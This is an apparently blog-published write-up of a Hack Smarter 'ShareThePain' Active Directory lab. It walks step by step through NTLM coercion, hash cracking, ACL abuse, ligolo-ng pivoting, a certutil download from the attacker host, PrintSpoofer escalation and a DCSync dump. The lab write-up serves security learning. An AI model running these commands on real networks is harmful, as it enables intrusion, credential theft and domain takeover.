---
title: "HSM - AD ShareThePain"
date: 2026-12-26
categories: [CTF, Active Directory]
tags: [active-directory, ntlm-theft, hash-cracking, acl-abuse, genericall, se-impersonate, mssql, pivoting, ligolo-ng]
description: Full domain compromise of the ShareThePain Active Directory lab, coercing NTLM auth from a writable SMB share, abusing a GenericAll edge, pivoting through an internal MSSQL instance with ligolo-ng, and escalating via SeImpersonatePrivilege to Domain Admin.
---

**Lab:** Hack Smarter Labs — *ShareThePain*

---

## Techniques Used

`Writable SMB share abuse` · `NTLM hash theft (NTLM Theft / nxc slinky)` · `Offline hash cracking` · `Password spraying` · `ACL abuse (Owner / GenericAll / WriteOwner)` · `Network pivoting (ligolo-ng)` · `Reaching loopback-bound services` · `SeImpersonatePrivilege abuse (PrintSpoofer)` · `Domain Admin group abuse` · `Pass-the-Hash` · `DCSync`

> **Attack path (TL;DR):** Start with a plain user account, `bob.ross`, that can't authenticate to LDAP but can write to an open SMB share → drop NTLM-coercion files onto that share with `nxc`'s `slinky` module → capture and crack bob.ross's own NTLMv2 hash → BloodHound shows bob.ross has **Owner / GenericAll / WriteOwner** over **alice.wonderland** → reset her password → alice.wonderland is in **Remote Management Users**, giving WinRM access → pivot internally with **ligolo-ng** to reach a **loopback-only MSSQL instance** invisible from the network → the MSSQL service account has **SeImpersonatePrivilege** → **PrintSpoofer** to SYSTEM → create a new account and add it to **Domain Admins** → **DCSync** the whole domain.

---

## Starting Credentials

```
bob.ross : 137Password123!@#
```

---

## Enumeration as bob.ross

### LDAP

```bash
ldapsearch -x -H ldap://10.1.48.39:389 -b "dc=hack,dc=smarter"
```

```
result: 1 Operations error
text: 000004DC: LdapErr: DSID-0C090A58, comment: In order to perform this opera
 tion a successful bind must be completed on the connection., data 0, v4f7c
```

Anonymous bind isn't enabled, so LDAP is a dead end for now.

### SMB Shares

```bash
nxc smb 10.1.48.39 -u '' -p '' --shares
```

```
Windows Server 2022 Build 20348 x64 (name:DC01) (domain:hack.smarter) (signing:True) (SMBv1:False) (Null Auth:True) (DC:True)
Share           Permissions     Type       Remark
-----           -----------     ----       ------
ADMIN$                          DISKTREE   Remote Admin
C$                              DISKTREE   Default share
IPC$                            IPC        Remote IPC
NETLOGON                        DISKTREE   Logon server share 
Share           READ,WRITE      DISKTREE   
SYSVOL                          DISKTREE   Logon server share 
```

Null auth works for listing shares, and one of them — simply named **`Share`** — is both readable *and writable*, even anonymously. It's empty:

```bash
smbclient //10.1.48.39/Share
smb: \> dir
  .                                   D        0  Mon Sep 15 2025
  ..                                DHS        0  Fri Sep  5 2025
```

An empty-but-writable share isn't much use on its own — but if something on the domain side is actively scanning or indexing this share, a classic move is to drop files designed to coerce NTLM authentication the moment they're touched or previewed.

### Coercing NTLM Authentication

[NTLM Theft](https://github.com/Greenwolf/ntlm_theft) generates a whole bundle of files — `.lnk`, `.scf`, `.url`, Office documents with remote templates, etc. — each of which forces a Windows host to authenticate back to an attacker-controlled listener the moment it's opened, previewed, or in some cases just browsed to in Explorer.

```bash
python3 ntlm_theft.py -g all -s 192.168.1.97 -f import-file
```

This produces a folder full of coercion files, each annotated with how it gets triggered (`OPEN`, `BROWSE TO FOLDER`, `OPEN FROM DESKTOP`, etc.). Upload the whole batch to the writable share:

```bash
smbclient //10.1.48.39/Share
smb: \> PROMPT OFF
smb: \> mput *
```

With `responder` listening, nothing came back. Rather than troubleshoot Responder's config, NetExec has a purpose-built module for exactly this: **slinky**.

### nxc slinky

> `slinky` is a NetExec module that drops a malicious Windows shortcut (`.lnk`) file onto a writable SMB share to coerce NTLM authentication — no manual file generation required.

```bash
nxc smb hack.smarter -u '' -p '' -M slinky -o NAME=test SERVER=10.1.48.39
```

```
SLINKY  10.1.48.39  445  DC01  [+] Found writable share: Share
SLINKY  10.1.48.39  445  DC01  [+] Created LNK file on the Share share
```

Shortly after, an SMB authentication came in from **bob.ross** — the same account whose credentials we were given to start with, caught authenticating to our listener, hash and all:

```
[SMB] NTLMv2-SSP Client   : 10.1.48.39
[SMB] NTLMv2-SSP Username : HACK\bob.ross
[SMB] NTLMv2-SSP Hash     : bob.ross::HACK:4b2cb8c1548ab558:C344CA9481880A98F8DDBADC7D26EBDB:0101...
```

### Cracking the Hash

```bash
hashcat hash.txt /usr/share/wordlists/rockyou.txt
```

```
password found: 137Password123!@#
```

Which — conveniently — matches the exact password we were handed at the start of the lab. Confirmed:

```bash
nxc smb 10.1.48.39 -u 'bob.ross' -p '137Password123!@#'
```

```
[+] hack.smarter\bob.ross:137Password123!@# 
```

### User Enumeration

```bash
nxc smb 10.1.48.39 -u 'bob.ross' -p '137Password123!@#' --users
```

```
Administrator
Guest
krbtgt
bob.ross
alice.wonderland
tyler.ramsey
```

### Password Spraying

```bash
nxc smb 10.1.48.39 -u users.txt -p '137Password123!@#' --continue-on-success
```

Only bob.ross's own credential works — no password reuse across the other accounts.

### Kerberoasting / ASREPRoasting

```bash
impacket-GetUserSPNs 'hack.smarter/bob.ross:137Password123!@#' -dc-ip 10.1.48.39 -request -outputfile hashes.txt
# No entries found!
```

Expected — the earlier user enumeration showed no service accounts with SPNs set.

```bash
impacket-GetNPUsers hack.smarter/ -dc-ip 10.1.48.39 -usersfile users.txt -outputfile hashes.txt -request
# No user has UF_DONT_REQUIRE_PREAUTH set
```

Both roasting avenues are closed. Time for BloodHound.

### BloodHound as bob.ross

```bash
nxc ldap 10.1.48.39 -u 'bob.ross' -p '137Password123!@#' --bloodhound --collection All --dns-server 10.1.48.39
```

![BloodHound showing bob.ross's group memberships — only default groups (Domain Users, Authenticated Users, Everyone, Users, Pre-Windows 2000 Compatible Access), nothing privileged](/assets/sharethepain/01-bloodhound-bobross-memberof.png)

Group membership alone is unremarkable — just the default groups every domain user lands in. The interesting part is in bob.ross's **outbound object control**:

![BloodHound showing bob.ross has Owns, GenericAll, and WriteOwner edges directly onto alice.wonderland](/assets/sharethepain/02-bloodhound-bobross-outbound-genericall-alice.png)

bob.ross has **Owns**, **GenericAll**, and **WriteOwner** permissions directly on **alice.wonderland**. Any one of these would be enough — `GenericAll` alone gives full control over the target object, including resetting its password outright.

### Resetting alice.wonderland's Password

```bash
nxc smb 10.1.48.39 --dns-server 10.1.48.39 \
    -u 'bob.ross' -p '137Password123!@#' \
    -M change-password \
    -o USER='alice.wonderland' NEWPASS='Password123!'
```

```
[+] Successfully changed password for alice.wonderland
```

---

## Enumeration as alice.wonderland

```bash
nxc smb 10.1.48.39 -u 'alice.wonderland' -p 'Password123!'
```

```
[+] hack.smarter\alice.wonderland:Password123! 
```

### BloodHound as alice.wonderland

![BloodHound showing alice.wonderland's group memberships, including Remote Management Users alongside the default groups](/assets/sharethepain/03-bloodhound-alice-memberof.png)

alice.wonderland has **no outbound object control** — no further ACL abuse path from here. But she *is* a member of **Remote Management Users**, which means WinRM should be reachable.

### WinRM

```bash
nxc winrm 10.1.48.39 -u 'alice.wonderland' -p 'Password123!'
```

```
[+] hack.smarter\alice.wonderland:Password123! (Pwn3d!)
```

### AD CS Enumeration

```bash
certipy-ad find -u 'alice.wonderland@hack.smarter' -p 'Password123!' \
  -dc-ip 10.1.48.39 -vulnerable -stdout \
  -ldap-scheme ldap -ldap-port 389 \
  -no-ldap-channel-binding -no-ldap-signing
```

```
[*] Found 0 certificate templates
[*] Found 0 certificate authorities
[!] Could not find any CAs
[!] Could not find any certificate templates
```

No AD CS footprint on this box — that avenue's closed too. Time to get a shell.

---

## Shell Access and Internal Recon

```bash
evil-winrm -i 10.1.48.39 -u 'alice.wonderland' -p 'Password123!'
```

`whoami /all` confirms alice.wonderland is only in **Remote Management Users**, **Users**, and the usual well-known groups — nothing privileged locally either.

Poking around `C:\`:

```
d-----        12/25/2026   3:48 AM                Share
d-----          9/3/2025   2:06 PM                SQL2019
```

A `SQL2019` directory plus a `SQLEXPRESS.exe` binary under `C:\Temp` strongly suggests MSSQL is running internally — even though the earlier nmap scan showed no port 1433 exposed externally. Checking locally confirms it:

```powershell
netstat -ano
```

```
TCP    127.0.0.1:1433         0.0.0.0:0              LISTENING       4192
```

MSSQL is running, but it's bound to **loopback only** — invisible from the network, and invisible to nmap from outside the box. To reach it, we need to pivot *through* the DC itself.

---

## Pivoting with ligolo-ng

### 1. Build the tunnel interface (attacker box)

```bash
sudo ip tuntap add user $(whoami) mode tun ligolo
sudo ip link set ligolo mtu 1200
sudo ip link set ligolo up
```

**Why `mtu 1200`:** the agent's traffic rides inside the lab VPN (`tun0`), which itself has a 1200-byte MTU. The ligolo interface defaults to 1500 — packets larger than the VPN could carry were silently dropped, killing the tunnel with no clear error. Matching the MTU to the VPN's own fixed the random disconnects.

### 2. Start the proxy and the agent

```bash
# attacker box
./proxy -selfcert
```

```powershell
# DC01, via Evil-WinRM
.\agent.exe -connect 10.200.151.238:11601 -ignore-cert -retry
```

`-selfcert` is a self-signed TLS cert (fine for lab use), `-ignore-cert` tells the agent to accept it, and `-retry` keeps it reconnecting if the link blips.

### 3. The routes — the part that actually matters

```bash
# A) the DC's internal subnet, through the tunnel
sudo ip route add 10.1.0.0/18 dev ligolo

# B) the loop-fix — keep the agent's own IP on the real VPN path
sudo ip route add 10.1.48.39/32 via 10.200.0.1 dev tun0
```

**Route A** sends traffic for `10.1.0.0/18` (the DC's own subnet) through the tunnel, so internal hosts become reachable.

**Route B** is the one that actually keeps the tunnel alive. The agent reaches the proxy *from* `10.1.48.39`, over `tun0` — but `10.1.48.39` falls inside `10.1.0.0/18`, the subnet we just routed into the tunnel. Without this fix, the agent's own connection back to the proxy gets swallowed by the tunnel it's trying to keep open — the tunnel tries to carry its own lifeline and strangles itself (the agent dropped after ~4 seconds, repeatedly). Since a `/32` route is more specific than a `/18`, it pins the agent's own IP back onto the real VPN path, breaking the loop. That's what finally let it stay connected.

### 4. Start the tunnel

```
session   → select the DC01 session
start
```

(A `Could not add route … operation not permitted` warning here is harmless — the proxy runs non-root, so routes are added manually instead of letting it manage them.)

### 5. Reaching the loopback-bound MSSQL

Ligolo-ng has a built-in trick for exactly this situation — a service bound to `127.0.0.1` on the far side of the tunnel:

```bash
sudo ip route add 240.0.0.1/32 dev ligolo
```

`240.0.0.1` is a reserved, never-routed address that ligolo hardcodes to mean "the active agent's own `127.0.0.1`." Traffic sent to it gets forwarded straight to the DC's loopback interface:

```bash
nmap -sT -Pn -p 1433 240.0.0.1
```

```
PORT     STATE    SERVICE
1433/tcp filtered ms-sql-s
```

```bash
nxc mssql 240.0.0.1 -u 'alice.wonderland' -p 'Password123!' -d hack.smarter -x "whoami"
```

```
[+] hack.smarter\alice.wonderland:Password123! (Pwn3d!)
nt service\mssql$sqlexpress
```

We're executing commands as the **MSSQL service account** — a loopback-only service that would have been completely invisible without the pivot.

---

## Privilege Escalation — SeImpersonate → SYSTEM

```bash
nxc mssql 240.0.0.1 -u 'alice.wonderland' -p 'Password123!' -d hack.smarter -x "whoami /priv"
```

```
SeChangeNotifyPrivilege       Bypass traverse checking                  Enabled
SeManageVolumePrivilege       Perform volume maintenance tasks          Enabled
SeImpersonatePrivilege        Impersonate a client after authentication Enabled
SeCreateGlobalPrivilege       Create global objects                     Enabled
```

**`SeImpersonatePrivilege`** lets a process adopt the security context of another user that connects to it — the classic primary path from a service account to `NT AUTHORITY\SYSTEM`.

### PrintSpoofer

```bash
wget https://github.com/itm4n/PrintSpoofer/releases/download/v1.0/PrintSpoofer64.exe
python3 -m http.server 8000
```

Pull it onto the DC via the already-established mssql command execution:

```bash
nxc mssql 240.0.0.1 -u 'alice.wonderland' -p 'Password123!' -d hack.smarter \
  -x "certutil -urlcache -f http://10.200.151.238:8000/PrintSpoofer64.exe C:\temp\ps.exe"
```

Confirmed working:

```
[+] Found privilege: SeImpersonatePrivilege
[+] Named pipe listening...
[+] CreateProcessAsUser() OK
```

---

## Domain Admin and DCSync

With command execution as SYSTEM, create a controlled account and add it straight to **Domain Admins**:

```bash
nxc mssql 240.0.0.1 -u 'alice.wonderland' -p 'Password123!' -d hack.smarter \
  -x 'C:\temp\ps.exe -c "cmd /c net user pwned P@ssw0rd123! /add /domain"'

nxc mssql 240.0.0.1 -u 'alice.wonderland' -p 'Password123!' -d hack.smarter \
  -x 'C:\temp\ps.exe -c "cmd /c net group \"Domain Admins\" pwned /add /domain"'
```

> `PrintSpoofer -c` doesn't echo the child command's stdout, so the new account is confirmed separately rather than trusting the command's own output.

### Confirming Domain Admin

```bash
nxc winrm 10.1.48.39 -u 'pwned' -H '7dfa0531d73101ca080c7379a9bff1c7'
```

```
[+] hack.smarter\pwned:7dfa0531... (Pwn3d!)
```

`(Pwn3d!)` on WinRM means an interactive admin shell is available via `evil-winrm`. From that shell, `whoami /all` confirms:

```
HACK\Domain Admins       Group   S-1-5-21-...-512   Enabled
BUILTIN\Administrators   Alias   S-1-5-32-544       Enabled, Group owner
```

### Dumping the Domain

```bash
impacket-secretsdump 'hack.smarter/pwned:P@ssw0rd123!@10.1.48.39' -just-dc
```

```
Administrator:500:aad3b435b51404eeaad3b435b51404ee:ddf5eb5351c272cb8cc4eae015f14e3a:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
krbtgt:502:aad3b435b51404eeaad3b435b51404ee:b80e616c008a2f5c3a8221d3e145a6c8:::
bob.ross:1103:aad3b435b51404eeaad3b435b51404ee:9d38787987965be4bf84ac282ea5d508:::
alice.wonderland:1104:aad3b435b51404eeaad3b435b51404ee:2b576acbe6bcfda7294d6bd18041b8fe:::
tyler.ramsey:1105:aad3b435b51404eeaad3b435b51404ee:3a63018a2129727a5479eee0e7e9858f:::
pwned:4101:aad3b435b51404eeaad3b435b51404ee:7dfa0531d73101ca080c7379a9bff1c7:::
DC01$:1000:aad3b435b51404eeaad3b435b51404ee:f989ad37cfdc8fffee87322015eacc42:::
```

**Domain compromised.** 🏁

---

## Appendix — Loot

```
bob.ross          : 137Password123!@#                        (initial creds, confirmed via cracked NTLMv2 hash)
alice.wonderland  : Password123!                              (reset via bob.ross's GenericAll)
pwned             : NT 7dfa0531d73101ca080c7379a9bff1c7        (created via SeImpersonate → SYSTEM, added to Domain Admins)
Administrator     : NT ddf5eb5351c272cb8cc4eae015f14e3a        (recovered via DCSync)
```

### Techniques Used

`Writable SMB share abuse` · `NTLM hash theft` · `Offline hash cracking` · `Password spraying` · `GenericAll / Owner / WriteOwner abuse` · `ligolo-ng pivoting` · `Loopback service access via magic IP` · `SeImpersonatePrivilege → SYSTEM (PrintSpoofer)` · `Domain Admin group abuse` · `Pass-the-Hash` · `DCSync`
